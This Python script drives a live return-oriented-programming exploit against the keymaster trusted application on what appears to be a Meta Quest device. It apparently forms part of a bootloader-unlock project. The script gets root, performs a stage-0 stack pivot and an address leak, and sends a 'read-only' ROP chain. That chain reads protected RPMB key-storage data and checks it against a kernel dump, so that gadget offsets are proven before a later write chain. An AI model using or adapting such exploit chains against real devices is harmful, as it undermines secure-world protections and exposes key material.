#!/usr/bin/env python3
"""Stage-2 488 test: stage-0 pivot + READ-ONLY OVR0 ROP.

This runs the live keymaster ROP chain but requests only the read variant.
It never sends the write chain and never writes RPMB, /system, boot or vbmeta.
If the readback matches the independent EL1 RPMB dump, the 488 port's ROP
offsets are proven on the live keymaster before any irreversible write.
"""
import os
import struct
import sys
import time
import traceback

HERE = os.path.dirname(os.path.abspath(__file__))
SRC = os.path.join(HERE, 'src')
if SRC not in sys.path:
    sys.path.insert(0, SRC)

import rop_unlock
import unlock_core


def main():
    log = print
    dev = unlock_core.QuestDevice(log)
    dev.wait_for_device(timeout=30)
    dev.ensure_root()
    log('[*] root=%r su=%r' % (dev.root_mode, dev.su_path))
    rop_unlock.init_tw(os.path.join(dev.res, 'tw'))
    from ovr_rop_chains import build_ovr_inb, RSP_SZ

    rpmb_pre = dev.el1_rpmb_dump()
    flags_pre = struct.unpack_from('<I', rpmb_pre, 0x1808)[0]
    log('[*] EL1 RPMB OVR0 pre flags=%#x' % flags_pre)

    tcp = None
    try:
        tcp = dev.start_cc_passthrough(unlock_core.PORT)
        log('[*] bridge up; running stage-0 pivot probe (read-only stack probe)...')
        t0 = time.time()
        hit = rop_unlock.do_stage0(tcp, log)
        log('[+] stage-0 hit in %.1fs: %r' % (time.time() - t0, hit))
        if not rop_unlock.health(tcp):
            raise RuntimeError('keymaster unhealthy after stage-0')

        info = rop_unlock.get_leak(tcp, expect=hit)
        s_after, q_leak = info['S_after'], info['q_leak']
        log('[*] leak re-check OK: S_after=%#x' % s_after)

        kb = rop_unlock.fresh_kb(tcp)
        inb_r, end_r = build_ovr_inb('read', kb, hit['P0'], hit['P1'], hit['srv'],
                                     hit['km_base'], hit['cm_base'], s_after,
                                     q_leak=q_leak, exit_mode='mink')
        log('[*] read-only ROP request built: len=%#x chain_end=%#x' % (len(inb_r), end_r))
        sr, st, _, rsp = tcp.raw_req(0x2109, bytes(inb_r[4:]), RSP_SZ)
        log('[*] read-only ROP response: sr=%#x st=%#x rsp=%d' % (sr, st, len(rsp)))
        if sr != 0:
            raise RuntimeError('read-only ROP failed: sr=%#x st=%#x' % (sr, st))

        code_acbc = rsp[0x40:0x50]
        code_ad54 = rsp[0x50:0x60]
        acbc_ok = code_acbc == rop_unlock.km_file_va(0x1acbc, 16)
        ad54_ok = code_ad54 == rop_unlock.km_file_va(0x1ad54, 16)
        stor = rsp[0x60:0x80]
        srv_hdr = rsp[0x80:0xe0]
        d0_now = struct.unpack_from('<Q', srv_hdr, 0x30)[0]
        d1_now = struct.unpack_from('<Q', srv_hdr, 0x40)[0]
        fn_now = struct.unpack_from('<Q', srv_hdr, 0x20)[0]
        btmk = rsp[0x400:0x2400]
        el1_ok = btmk == rpmb_pre[0x1800:0x3800]
        flags_rop = struct.unpack_from('<I', btmk, 8)[0]
        log('  code_acbc=%s code_ad54=%s storage=%s' %
            (acbc_ok, ad54_ok, bool(stor[0] and struct.unpack_from('<Q', stor, 8)[0]
                                    and struct.unpack_from('<Q', stor, 16)[0])))
        log('  state d0=%s d1=%s fn=%s' %
            (d0_now == hit['P0'], d1_now == hit['P1'], fn_now == hit['km_base'] + 0x2b9c))
        log('  ROP BTMK == EL1 RPMB: %s; ROP flags=%#x EL1 flags=%#x' %
            (el1_ok, flags_rop, flags_pre))
        log('  health after read ROP: %s' % rop_unlock.health(tcp))
        if not (acbc_ok and ad54_ok and el1_ok and flags_rop == flags_pre):
            raise RuntimeError('read-only ROP cross-check FAILED')
        log('[+] READ-ONLY ROP CROSS-CHECK PASSED (no write chain sent)')
    except Exception:
        traceback.print_exc()
        raise
    finally:
        if tcp is not None:
            tcp.close()
        try:
            dev.stop_cc_passthrough()
        except Exception:
            pass
    log('[*] done; RPMB flags remain %#x' % flags_pre)


if __name__ == '__main__':
    main()
